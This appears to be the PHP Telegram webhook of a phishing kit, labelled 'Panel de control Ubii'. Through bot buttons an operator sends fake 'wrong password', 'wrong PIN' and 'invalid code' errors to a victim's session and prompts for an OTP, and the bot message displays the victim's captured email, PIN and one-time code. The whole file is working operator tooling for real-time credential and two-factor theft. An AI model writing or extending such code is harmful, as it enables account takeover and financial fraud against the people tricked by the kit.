<?php
require_once __DIR__ . '/config.php';

$raw = file_get_contents('php://input');
$update = json_decode($raw ?: '', true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = $cb['id'] ?? '';
$data = $cb['data'] ?? '';
$messageId = $cb['message']['message_id'] ?? null;

$parts = explode(':', $data, 3);
if (count($parts) !== 3 || $parts[0] !== 'action') {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '⚠️ Acción no reconocida',
    ]);
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId])) {
    telegram_request('answerCallbackQuery', [
        'callback_query_id' => $callbackId,
        'text' => '❌ Sesión no encontrada',
        'show_alert' => true,
    ]);
    exit;
}

$s = &$sessions[$sessionId];
$s['command_seq'] = ((int) ($s['command_seq'] ?? 0)) + 1;
$s['updated_at'] = date('Y-m-d H:i:s');

$feedbackText = '✅ Listo';
$statusLabel = '';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'login';
        $s['error_message'] = 'El correo electrónico o la contraseña no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'error_pin':
        $s['command'] = 'error_pin';
        $s['status'] = 'pin';
        $s['error_message'] = 'El PIN de 6 dígitos ingresado es incorrecto. Verifica e inténtalo de nuevo.';
        $feedbackText = '🔐 Error PIN enviado';
        $statusLabel = '🔐 Error PIN enviado';
        break;

    case 'pedir_otp':
        $s['command'] = 'pedir_otp';
        $s['status'] = 'congrats_identity';
        $s['error_message'] = '';
        $feedbackText = '📲 Pedir OTP activado';
        $statusLabel = '📲 Pedir OTP (Confeti -> Identidad -> Método)';
        break;

    case 'error_otp':
        $s['command'] = 'error_otp';
        $s['status'] = 'otp_entry';
        $s['error_message'] = 'El código de verificación ingresado no es válido o ha expirado.';
        $feedbackText = '⚠️ Error OTP enviado';
        $statusLabel = '⚠️ Error OTP enviado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        break;
}

save_sessions($sessions);

$presence = format_presence_badge($s);

telegram_request('answerCallbackQuery', [
    'callback_query_id' => $callbackId,
    'text' => "{$feedbackText} | {$presence}",
]);

$updatedMsg = "🎛️ <b>Panel de control Ubii</b>\n"
            . "📡 Estado en página: <b>{$presence}</b>\n"
            . "🆔 Sesión: <code>{$sessionId}</code>\n"
            . "📧 Correo: <code>" . htmlspecialchars($s['email'], ENT_QUOTES) . "</code>\n"
            . "📌 PIN: <code>" . htmlspecialchars($s['pin'], ENT_QUOTES) . "</code>\n"
            . "🔢 Último OTP: <code>" . htmlspecialchars($s['otp'], ENT_QUOTES) . "</code>\n"
            . "📡 Última acción: <b>{$statusLabel}</b>";

send_session_control_message($sessionId, $updatedMsg, $messageId);

echo 'OK';
